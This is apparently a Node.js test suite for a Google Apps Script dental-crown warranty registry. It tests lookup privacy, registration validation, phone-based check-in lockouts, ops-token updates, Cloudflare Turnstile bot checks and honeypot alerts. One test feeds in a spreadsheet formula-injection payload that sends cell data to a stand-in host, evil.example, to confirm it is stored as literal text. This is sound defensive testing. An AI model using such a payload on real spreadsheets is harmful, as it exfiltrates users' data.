const test = require('node:test');
const assert = require('node:assert/strict');
const { createGas, sheetDate } = require('./support/gas');
const { fixtureRows, RECENT, plusYears } = require('./support/fixtures');

const PII_KEYS = ['phone', 'email', 'locationIp', 'locationCity', 'locationRegion', 'locationCountry', 'ip', 'patient', 'patientName'];

function setup() {
  const gas = createGas();
  gas.load(fixtureRows());
  gas.props.set('OPS_TOKEN', 'test-ops-token-123');
  return gas;
}

function register(gas, over = {}) {
  return gas.post({
    action: 'register', id: 'ZIR-4510', patientName: 'Meera Joshi', phone: '+91 98220 11111',
    email: 'Meera@Example.com', consentAgreed: true,
    location: { city: 'Nagpur', region: 'Maharashtra', country: 'India', ip: '203.0.113.5' }, ...over
  });
}

function deepKeys(obj, out = []) {
  if (obj && typeof obj === 'object') for (const [k, v] of Object.entries(obj)) { out.push(k); deepKeys(v, out); }
  return out;
}

// ---------------------------------------------------------------- routing
test('ping reports version and nothing about the registry', () => {
  const gas = setup();
  const res = gas.get({ action: 'ping' });
  assert.equal(res.success, true);
  assert.equal(res.version, '2.3.0');
  assert.equal(res.totalCases, undefined);
});

test('web setup is refused; unknown actions and bad JSON fail cleanly', () => {
  const gas = setup();
  assert.equal(gas.get({ action: 'setup' }).code, 'INVALID_INPUT', 'a link (GET) can only ping or look up');
  assert.equal(gas.post({ action: 'setup' }).code, 'UNAUTHORIZED');
  assert.equal(gas.post({ action: 'drop_tables' }).code, 'UNKNOWN_ACTION');
  assert.equal(gas.post('{not json').code, 'INVALID_INPUT');
});

test('unexpected exceptions return a generic SERVER_ERROR without internals', () => {
  const gas = setup();
  gas.ctx.SpreadsheetApp.getActiveSpreadsheet = () => { throw new Error('secret internal path /x/y'); };
  const res = gas.get({ action: 'lookup', id: 'ZIR-4510' });
  assert.equal(res.code, 'SERVER_ERROR');
  assert.doesNotMatch(JSON.stringify(res), /secret internal/);
});

// ---------------------------------------------------------------- lookup
test('lookup of an unregistered dispatched case returns public details only', () => {
  const gas = setup();
  const res = gas.get({ action: 'lookup', id: 'zir-4510' });
  assert.equal(res.success, true);
  assert.equal(res.isRegistered, false);
  assert.equal(res.crown.crownId, 'ZIR-4510');
  assert.equal(res.crown.dispatchDate, RECENT);
  assert.equal(res.crown.warrantyYears, 7);
  assert.equal(res.crown.expiryDate, plusYears(RECENT, 7));
  assert.equal(res.crown.materialFull, 'Zirconia Crown · Multi-Layer 3D Pro');
  assert.equal(res.crown.warrantyId, `HLW ZIR 4510 ${RECENT.slice(2, 4)}${RECENT.slice(5, 7)}`);
  for (const k of PII_KEYS) assert.ok(!deepKeys(res).includes(k), `lookup leaked ${k}`);
});

test('lookup of a registered case never leaks patient data', () => {
  const gas = setup();
  const res = gas.get({ action: 'lookup', id: 'CER-8942' });
  assert.equal(res.isRegistered, true);
  assert.equal(res.maskedPhone, 'ending in 2345');
  assert.equal(res.crown, undefined);
  const body = JSON.stringify(res);
  for (const needle of ['JANE', '9822012345', 'jane@example.com', '203.0.113.19', 'Mumbai']) {
    assert.ok(!body.includes(needle), `lookup leaked ${needle}`);
  }
});

test('lookup rejects malformed IDs, unknown IDs and undispatched cases', () => {
  const gas = setup();
  assert.equal(gas.get({ action: 'lookup', id: 'ZIR4510' }).code, 'INVALID_INPUT');
  assert.equal(gas.get({ action: 'lookup', id: '' }).code, 'INVALID_INPUT');
  assert.equal(gas.get({ action: 'lookup', id: 'ZIR-9999' }).code, 'NOT_FOUND');
  assert.equal(gas.get({ action: 'lookup', id: 'CER-1001' }).code, 'NOT_DISPATCHED');
});

test('missing ops data stays empty — no invented dentist, clinic or shade', () => {
  const gas = setup();
  const { crown } = gas.get({ action: 'lookup', id: 'ZIR-2002' });
  assert.equal(crown.dentist, '');
  assert.equal(crown.clinic, '');
  assert.equal(crown.shade, '');
  assert.equal(crown.tooth, '');
  assert.equal(crown.caseRef, undefined, 'no job reference before registering (v2.3.0)');
  assert.equal(crown.product, '');
  assert.equal(crown.warrantyYears, 5);
  assert.equal(crown.expiryDate, plusYears(RECENT, 5));
});

test('dates in IST sheet cells are not shifted a day back', () => {
  const gas = setup();
  const sh = gas.sheet();
  sh.cells[1][2] = sheetDate(2026, 8, 19); // midnight IST = 18:30 previous day UTC
  sh.cells[1][4] = sheetDate(2031, 8, 19);
  const { crown } = gas.get({ action: 'lookup', id: 'ZIR-4510' });
  assert.equal(crown.dispatchDate, '2026-08-19');
  assert.equal(crown.expiryDate, '2031-08-19');
  assert.equal(crown.warrantyId, 'HLW ZIR 4510 2608');
});

// ---------------------------------------------------------------- register
test('registration writes patient columns as text, with consent and location', () => {
  const gas = setup();
  const res = register(gas);
  assert.equal(res.success, true);
  assert.equal(res.crown.patient, 'MEERA JOSHI');
  assert.equal(res.crown.maskedPhone, 'ending in 1111');
  assert.equal(res.crown.phone, undefined);
  assert.equal(res.crown.email, undefined);
  const row = gas.row('ZIR-4510');
  assert.equal(row[14], 'MEERA JOSHI');
  assert.equal(row[15], '919822011111');
  assert.equal(typeof row[15], 'string');
  assert.equal(row[16], 'meera@example.com');
  assert.deepEqual(row.slice(18, 22), ['Nagpur', 'Maharashtra', 'India', '203.0.113.5']);
  assert.match(row[22], /^AGREED - v1\.0 \[T&C \+ Privacy Policy\] @ \d{4}-\d{2}-\d{2} /);
});

test('registration validates every field', () => {
  const gas = setup();
  assert.equal(register(gas, { patientName: ' ' }).code, 'INVALID_INPUT');
  assert.equal(register(gas, { phone: '12345' }).code, 'INVALID_INPUT');
  assert.equal(register(gas, { phone: '1234567890123456' }).code, 'INVALID_INPUT');
  assert.equal(register(gas, { email: 'not-an-email' }).code, 'INVALID_INPUT');
  assert.equal(register(gas, { consentAgreed: false }).code, 'INVALID_INPUT');
  assert.equal(register(gas, { id: 'ZIR45' }).code, 'INVALID_INPUT');
  assert.equal(register(gas, { id: 'ZIR-9999' }).code, 'NOT_FOUND');
  assert.equal(register(gas, { id: 'CER-1001' }).code, 'NOT_DISPATCHED');
  assert.equal(gas.row('ZIR-4510')[15], '', 'nothing written after rejected attempts');
});

test('a registered phone can never be replaced from the web', () => {
  const gas = setup();
  assert.equal(register(gas).success, true);
  const second = register(gas, { patientName: 'Attacker', phone: '9111111111' });
  assert.equal(second.code, 'ALREADY_REGISTERED');
  assert.equal(second.maskedPhone, 'ending in 1111');
  assert.equal(gas.row('ZIR-4510')[14], 'MEERA JOSHI');
  assert.equal(gas.row('ZIR-4510')[15], '919822011111');
});

test('formula-looking input is stored as literal text, never executed', () => {
  const gas = setup();
  const evil = '=IMPORTXML("http://evil.example/?"&A1,"//a")';
  const res = register(gas, { patientName: evil, email: '', location: { city: '=1+1', region: '+cmd', country: '@SUM(A1)', ip: '-2+3' } });
  assert.equal(res.success, true);
  const row = gas.row('ZIR-4510');
  assert.ok(!row.includes('#FORMULA_EXECUTED'), 'a formula was stored');
  assert.equal(row[14], evil.toUpperCase());
  assert.equal(row[18], '=1+1');
});

test('overlong and control-character input is trimmed', () => {
  const gas = setup();
  register(gas, { patientName: 'A'.repeat(500) + '\u0007' });
  assert.equal(gas.row('ZIR-4510')[14].length, 80);
});

test('registration returns BUSY instead of racing when the lock is held', () => {
  const gas = setup();
  gas.lock.held = true;
  assert.equal(register(gas).code, 'BUSY');
  gas.lock.held = false;
  assert.equal(register(gas).success, true);
});

test('a link (GET) can not register, check in, or send what Hesyra Ops sends (v2.3.0)', () => {
  const gas = setup();
  const before = JSON.stringify(gas.sheet().rows());
  assert.equal(gas.get({ action: 'register', id: 'EMX-1001', patientName: 'Old Client', phone: '9876543210', consentAgreed: 'true', city: 'Delhi' }).code, 'INVALID_INPUT');
  assert.equal(gas.get({ action: 'verify_login', id: 'CER-8942', phone: '9822012345' }).code, 'INVALID_INPUT');
  assert.equal(gas.get({ action: 'ops_update', token: 'test-ops-token-123', id: 'ZIR-4510', dispatchStatus: 'Delivered' }).code, 'INVALID_INPUT');
  assert.equal(gas.get({ action: 'set_marks', token: 'test-ops-token-123', ids: 'ZIR-4510', opsUrl: 'https://x.example' }).code, 'INVALID_INPUT');
  assert.equal(JSON.stringify(gas.sheet().rows()), before, 'nothing changed');
  assert.equal(gas.get({ action: 'ping' }).success, true);
  assert.equal(gas.get({ action: 'lookup', id: 'ZIR-4510' }).success, true);
});

// ---------------------------------------------------------------- verify_login
test('check-in matches the last 10 digits regardless of formatting', () => {
  const gas = setup();
  const res = gas.post({ action: 'verify_login', id: 'CER-8942', phone: '+91-98220 12345' });
  assert.equal(res.success, true);
  assert.equal(res.crown.patient, 'JANE DOE');
  assert.equal(res.crown.maskedPhone, 'ending in 2345');
  for (const k of ['phone', 'email', 'locationIp', 'locationCity']) assert.equal(res.crown[k], undefined);
  assert.match(String(gas.row('CER-8942')[23]), /\d/);
});

test('wrong phone is rejected and locks out after 5 attempts, even for the right phone', () => {
  const gas = setup();
  for (let i = 1; i <= 4; i++) {
    const r = gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9000000000' });
    assert.equal(r.code, 'WRONG_PHONE');
    assert.equal(r.attemptsLeft, 5 - i);
  }
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9000000000' }).code, 'LOCKED');
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9822012345' }).code, 'LOCKED');
  gas.cache.clear(); // lockout expires
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9822012345' }).success, true);
});

test('successful check-in resets the failure counter', () => {
  const gas = setup();
  for (let i = 0; i < 3; i++) gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9000000000' });
  gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9822012345' });
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9000000000' }).attemptsLeft, 4);
});

test('check-in on unregistered / unknown cases and short phones', () => {
  const gas = setup();
  assert.equal(gas.post({ action: 'verify_login', id: 'ZIR-4510', phone: '9822012345' }).code, 'NOT_REGISTERED');
  assert.equal(gas.post({ action: 'verify_login', id: 'ZIR-9999', phone: '9822012345' }).code, 'NOT_FOUND');
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '12345' }).code, 'INVALID_INPUT');
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '' }).code, 'INVALID_INPUT');
});

test('registeredAt stored as a sheet datetime is returned as text', () => {
  const gas = setup();
  const res = gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9822012345' });
  assert.equal(res.crown.registeredAt, '2026-01-02 10:00:00');
});

// ---------------------------------------------------------------- ops_update
test('ops_update fails closed without a configured token', () => {
  const gas = setup();
  gas.props.delete('OPS_TOKEN');
  assert.equal(gas.post({ action: 'ops_update', token: '', id: 'ZIR-4510', dispatchStatus: 'Delivered' }).code, 'UNAUTHORIZED');
  gas.props.set('OPS_TOKEN', 'x'.repeat(32));
  assert.equal(gas.post({ action: 'ops_update', token: 'wrong', id: 'ZIR-4510' }).code, 'UNAUTHORIZED');
  assert.equal(gas.post({ action: 'ops_update', id: 'ZIR-4510' }).code, 'UNAUTHORIZED');
  assert.equal(gas.row('ZIR-4510')[1], 'Dispatched');
});

test('ops_update updates an existing case and recomputes expiry', () => {
  const gas = setup();
  const res = gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'CER-1001', dispatchStatus: 'Dispatched', dispatchDate: '2026-09-01', warrantyYears: 7, clinic: 'New Clinic' });
  assert.equal(res.success, true);
  assert.equal(res.created, false);
  assert.equal(res.crown.dispatchDate, '2026-09-01');
  assert.equal(res.crown.expiryDate, '2033-09-01');
  assert.equal(res.crown.clinic, 'New Clinic');
  assert.equal(gas.get({ action: 'lookup', id: 'CER-1001' }).success, true);
});

test('ops_update never touches patient columns', () => {
  const gas = setup();
  gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'CER-8942', notes: 'Remake shipped' });
  const row = gas.row('CER-8942');
  assert.equal(row[14], 'JANE DOE');
  assert.equal(row[15], '9822012345');
  assert.equal(row[13], 'Remake shipped');
});

test('ops_update creates new cases without invented data', () => {
  const gas = setup();
  const res = gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'zir-7777' });
  assert.equal(res.created, true);
  const row = gas.row('ZIR-7777');
  assert.equal(row[1], 'In Production');
  assert.equal(row[2], '');
  assert.equal(row[11], '', 'no default doctor');
  assert.equal(row[10], '', 'no default clinic');
  assert.equal(gas.get({ action: 'lookup', id: 'ZIR-7777' }).code, 'NOT_DISPATCHED');
});

test('ops_update marks dispatch today when status is Dispatched without a date', () => {
  const gas = setup();
  const res = gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'ZIR-8888', dispatchStatus: 'Dispatched', material: 'Zirconia Crown' });
  assert.match(res.crown.dispatchDate, /^\d{4}-\d{2}-\d{2}$/);
  assert.equal(res.crown.expiryDate, plusYears(res.crown.dispatchDate, 5));
});

test('ops_update validates dates, years and IDs', () => {
  const gas = setup();
  const base = { action: 'ops_update', token: 'test-ops-token-123', id: 'ZIR-4510' };
  assert.equal(gas.post({ ...base, dispatchDate: '31-31-2026' }).code, 'INVALID_INPUT');
  assert.equal(gas.post({ ...base, dispatchDate: '2026-02-30' }).code, 'INVALID_INPUT');
  assert.equal(gas.post({ ...base, warrantyYears: 0 }).code, 'INVALID_INPUT');
  assert.equal(gas.post({ ...base, warrantyYears: 'ten' }).code, 'INVALID_INPUT');
  assert.equal(gas.post({ ...base, id: 'BAD' }).code, 'INVALID_INPUT');
  assert.equal(gas.post({ ...base, dispatchDate: '19/08/2026' }).crown.dispatchDate, '2026-08-19');
});

test('ops_update stores formula-looking ops text literally', () => {
  const gas = setup();
  gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'ZIR-4510', notes: '=HYPERLINK("x")' });
  assert.equal(gas.row('ZIR-4510')[13], '=HYPERLINK("x")');
  gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'ZIR-4510', dispatchStatus: 'Delivered' });
  assert.ok(!gas.row('ZIR-4510').includes('#FORMULA_EXECUTED'));
});

// ---------------------------------------------------------------- helpers & triggers
test('expiry handles leap days and invalid input', () => {
  const gas = setup();
  assert.equal(gas.ctx.computeExpiryDate('2024-02-29', 5), '2029-02-28');
  assert.equal(gas.ctx.computeExpiryDate('2024-02-29', 4), '2028-02-29');
  assert.equal(gas.ctx.computeExpiryDate('garbage', 5), '');
  assert.equal(gas.ctx.normalizeDate('2026-13-01'), '');
});

test('onEdit recomputes expiry for single and pasted multi-row edits', () => {
  const gas = setup();
  const sh = gas.sheet();
  sh.write(2, 3, '2026-03-01');
  sh.write(3, 4, 2);
  gas.ctx.onEdit({ range: sh.getRange(2, 3, 2, 2) });
  assert.equal(gas.ctx.normalizeDate(gas.row('ZIR-4510')[4]), '2033-03-01');
  assert.equal(gas.ctx.normalizeDate(gas.row('EMX-1001')[4]), plusYears(gas.ctx.normalizeDate(gas.row('EMX-1001')[2]), 2));
});

test('onEdit stamps dispatch date when status becomes Dispatched', () => {
  const gas = setup();
  const sh = gas.sheet();
  sh.write(5, 2, 'Dispatched'); // CER-1001
  gas.ctx.onEdit({ range: sh.getRange(5, 2) });
  const row = gas.row('CER-1001');
  assert.ok(row[2] instanceof Date);
  assert.ok(row[4] instanceof Date);
});

test('seedDemoCases refuses to touch a registry that already has data', () => {
  const gas = setup();
  assert.match(gas.ctx.seedDemoCases(), /already has data/);
  gas.load([]);
  assert.match(gas.ctx.seedDemoCases(), /Seeded 4/);
});

// ---------------------------------------------------------------- the lab's code system (v2.8.0)
test('W26-004817 cards: valid, created by ops_update, found by lookup; ZIR-4510 still works', () => {
  const gas = setup();
  assert.equal(gas.get({ action: 'lookup', id: 'W26-000001' }).code, 'NOT_FOUND');
  assert.equal(gas.get({ action: 'lookup', id: 'W26-00001' }).code, 'INVALID_INPUT');
  assert.equal(gas.get({ action: 'lookup', id: 'W2-6004817' }).code, 'INVALID_INPUT');
  const res = gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'W26-004817', dispatchStatus: 'Dispatched', dispatchDate: '2026-11-14', warrantyYears: 7, material: 'Zirconia Crown' });
  assert.equal(res.success, true, JSON.stringify(res));
  assert.equal(res.created, true);
  assert.equal(res.crown.expiryDate, '2033-11-14');
  assert.equal(gas.get({ action: 'lookup', id: 'W26-004817' }).success, true);
  assert.equal(gas.get({ action: 'lookup', id: 'ZIR-4510' }).success, true);
});

// ---------------------------------------------------------------- bot check (Turnstile, v2.9.0)
test('without TURNSTILE_SECRET there is no bot check and nothing is fetched', () => {
  const gas = setup();
  assert.equal(register(gas).success, true);
  assert.equal(gas.fetches.length, 0);
});

test('with TURNSTILE_SECRET, registering and checking in need a token Cloudflare accepts', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'secret-x');
  let res = register(gas);
  assert.equal(res.success, false);
  assert.equal(res.code, 'BOT_CHECK');
  assert.equal(gas.fetches.length, 0, 'no token: refused without asking Cloudflare');
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9822012345' }).code, 'BOT_CHECK');

  gas.net.answer = () => ({ code: 200, body: '{"success":false,"error-codes":["invalid-input-response"]}' });
  res = register(gas, { botToken: 'forged' });
  assert.equal(res.code, 'BOT_CHECK');
  assert.equal(gas.fetches[0].url, 'https://challenges.cloudflare.com/turnstile/v0/siteverify');
  assert.deepEqual(JSON.parse(JSON.stringify(gas.fetches[0].options.payload)), { secret: 'secret-x', response: 'forged' });

  gas.net.answer = () => ({ code: 200, body: '{"success":true}' });
  res = register(gas, { botToken: 'good' });
  assert.equal(res.success, true);
  assert.equal(gas.row('ZIR-4510')[0], 'ZIR-4510');
});

test('a lookup needs the bot check (v2.3.0) unless Hesyra Ops asks with its token; ops_update never does', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'secret-x');
  assert.equal(gas.post({ action: 'lookup', id: 'ZIR-4510' }).code, 'BOT_CHECK', 'no token: refused (card numbers can not be walked)');
  assert.equal(gas.get({ action: 'lookup', id: 'ZIR-4510' }).code, 'BOT_CHECK', '...by a link either');
  assert.equal(gas.post({ action: 'lookup', id: 'ZIR-4510', token: 'wrong' }).code, 'BOT_CHECK');
  assert.equal(gas.post({ action: 'lookup', id: 'ZIR-4510', token: 'test-ops-token-123' }).success, true, 'Hesyra Ops with its token');
  gas.net.answer = () => ({ code: 200, body: '{"success":true}' });
  assert.equal(gas.post({ action: 'lookup', id: 'ZIR-4510', botToken: 'tok-person' }).success, true, 'a person (Cloudflare says yes)');
  assert.notEqual(gas.post({ action: 'ops_update', token: 'test-ops-token-123', id: 'ZIR-4510', dispatchStatus: 'Dispatched' }).code, 'BOT_CHECK');
});

test('if Cloudflare cannot be reached, the patient is let through (logged)', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'secret-x');
  gas.net.answer = () => { throw new Error('DNS error'); };
  assert.equal(register(gas, { botToken: 't' }).success, true);
  gas.net.answer = () => ({ code: 503, body: '' });
  assert.notEqual(gas.post({ action: 'verify_login', id: 'ZIR-4510', phone: '+91 98220 11111', botToken: 't' }).code, 'BOT_CHECK');
});

// ---------------------------------------------------------------- the safeguard (v2.11.0)
test('a wrong secret key never stops a patient, and ping reports it', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'wrong');
  gas.net.answer = () => ({ code: 200, body: '{"success":false,"error-codes":["invalid-input-secret"]}' });
  assert.equal(register(gas, { botToken: 't' }).success, true, 'let through');
  let ping = gas.post({ action: 'ping' });
  assert.equal(ping.botCheck.on, true);
  assert.equal(ping.botCheck.problem, 'key');
  assert.deepEqual([...ping.botCheck.codes], ['invalid-input-secret']);
  // Put right: a good token clears it
  gas.net.answer = () => ({ code: 200, body: '{"success":true}' });
  assert.notEqual(gas.post({ action: 'verify_login', id: 'ZIR-4510', phone: '+91 98220 11111', botToken: 'good' }).code, 'BOT_CHECK');
  ping = gas.post({ action: 'ping' });
  assert.equal(ping.botCheck.problem, undefined);
});

test('ping tests the secret key with Cloudflare, at most every 6 hours', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'wrong');
  gas.net.answer = () => ({ code: 200, body: '{"success":false,"error-codes":["invalid-input-secret"]}' });
  assert.equal(gas.post({ action: 'ping' }).botCheck.problem, 'key');
  assert.equal(gas.fetches.length, 1);
  assert.equal(gas.fetches[0].options.payload.response, 'hesyra-key-test');
  gas.post({ action: 'ping' });
  assert.equal(gas.fetches.length, 1, 'not tested again within 6 hours');
});

test('the page could not run the check: setup reasons let the patient through (10 an hour, v2.3.0); bot answers do not', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'secret-x');
  assert.equal(register(gas, { botError: '300010' }).code, 'BOT_CHECK', 'a failed challenge is still refused');
  assert.equal(register(gas, { botError: 'timeout' }).code, 'BOT_CHECK');
  assert.equal(register(gas, { botError: '110200' }).success, true, 'this address not on the widget: let through');
  const ping = gas.post({ action: 'ping' });
  assert.equal(ping.botCheck.problem, 'page');
  assert.equal(ping.botCheck.code, '110200');
  assert.equal(ping.botCheck.setup, true);
  let through = 1;
  for (let i = 0; i < 35; i++) if (gas.post({ action: 'verify_login', id: 'ZIR-4510', phone: '+91 98220 11111', botError: 'load' }).code !== 'BOT_CHECK') through++;
  assert.equal(through, 10, 'at most 10 an hour');
});

test('check-ins let through that way never lock a card; one that says so itself is not believed (v2.3.0)', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'secret-x');
  for (let i = 0; i < 8; i++) gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9000000000', botError: 'load' });
  gas.net.answer = () => ({ code: 200, body: '{"success":true}' });
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '+91-98220 12345', botToken: 'tok' }).success, true, 'the patient still checks in');
  for (let i = 0; i < 5; i++) gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9000000000', botToken: 'tok', _letThrough: true });
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '+91-98220 12345', botToken: 'tok' }).code, 'LOCKED', 'a request claiming _letThrough still counts');
});

// ---------------------------------------------------------------- honeypots (v2.12.0)
const OPS = 'https://ops.example';
const marked = () => { const gas = setup(); assert.equal(gas.post({ action: 'set_marks', token: 'test-ops-token-123', ids: ['ZIR-4510'], opsUrl: OPS + '/' }).success, true); return gas; };
const told = (gas) => gas.fetches.filter(f => f.url === OPS + '/api/integrations/warranty/alert').map(f => JSON.parse(f.options.payload));

test('only Hesyra Ops (its token) can say which cards are bait; they are kept off the sheet', () => {
  const gas = setup();
  assert.equal(gas.post({ action: 'set_marks', token: 'wrong', ids: ['ZIR-4510'], opsUrl: OPS }).code, 'UNAUTHORIZED');
  assert.equal(gas.props.get('HONEY_IDS'), undefined);
  const before = JSON.stringify(gas.sheet().rows());
  assert.equal(gas.post({ action: 'set_marks', token: 'test-ops-token-123', ids: ['ZIR-4510', 'not an id'], opsUrl: OPS }).marks, 1);
  assert.equal(gas.props.get('HONEY_IDS'), 'ZIR-4510');
  assert.equal(JSON.stringify(gas.sheet().rows()), before, 'nothing written to the sheet');
});

test('a bait card looked up, registered or checked in: Hesyra Ops is told (once per 10 minutes each); the answer is the usual one', () => {
  const gas = marked();
  const res = gas.get({ action: 'lookup', id: 'ZIR-4510' });
  assert.equal(res.success, true);
  let t = told(gas);
  assert.equal(t.length, 1);
  assert.deepEqual({ id: t[0].id, action: t[0].action, token: t[0].token }, { id: 'ZIR-4510', action: 'lookup', token: 'test-ops-token-123' });
  gas.get({ action: 'lookup', id: 'ZIR-4510' });
  assert.equal(told(gas).length, 1, 'not again within 10 minutes');
  gas.get({ action: 'lookup', id: 'CER-8942' });
  assert.equal(told(gas).length, 1, 'other cards: nothing');
  assert.equal(register(gas).success, true);
  t = told(gas);
  assert.equal(t.length, 2);
  assert.equal(t[1].action, 'register');
  assert.equal(t[1].registered, true);
});

test('the hidden field filled: refused like the bot check, counted for Hesyra Ops (one report per 10 minutes)', () => {
  const gas = marked();
  assert.equal(register(gas, { hx_ref: 'http://spam.example' }).code, 'BOT_CHECK');
  assert.equal(gas.post({ action: 'verify_login', id: 'CER-8942', phone: '9822012345', hx_ref: 'x' }).code, 'BOT_CHECK');
  const t = told(gas);
  assert.equal(t.length, 1);
  assert.equal(t[0].kind, 'trap');
  assert.equal(register(gas, { hx_ref: '' }).success, true, 'left empty: as usual');
});

// ---------------------------------------------------------------- the demo crown (v2.10.0)
test('the demo crown is always new, can be registered again and again, and writes nothing', () => {
  const gas = setup();
  const before = JSON.stringify(gas.sheet().rows());
  for (let i = 0; i < 2; i++) {
    const look = gas.get({ action: 'lookup', id: 'DEM-1234' });
    assert.equal(look.success, true);
    assert.equal(look.isRegistered, false);
    assert.equal(look.crown.demo, true);
    const res = register(gas, { id: 'DEM-1234', patientName: 'Asha Rao', phone: '98000 00000' });
    assert.equal(res.success, true);
    assert.equal(res.crown.patient, 'ASHA RAO');
    assert.equal(res.crown.warrantyId, 'DEMO ONLY');
    assert.equal(res.crown.demo, true);
  }
  assert.equal(JSON.stringify(gas.sheet().rows()), before);
});

test('the demo crown checks in with 99999 99999 and never locks', () => {
  const gas = setup();
  for (let i = 0; i < 8; i++) assert.equal(gas.post({ action: 'verify_login', id: 'DEM-1234', phone: '9000000000' }).code, 'WRONG_PHONE');
  const res = gas.post({ action: 'verify_login', id: 'dem-1234', phone: '+91 99999 99999' });
  assert.equal(res.success, true);
  assert.equal(res.crown.patient, 'DEMO PATIENT');
  assert.equal(res.crown.demo, true);
});

test('the bot check covers the demo too', () => {
  const gas = setup();
  gas.props.set('TURNSTILE_SECRET', 'secret-x');
  assert.equal(register(gas, { id: 'DEM-1234' }).code, 'BOT_CHECK');
});
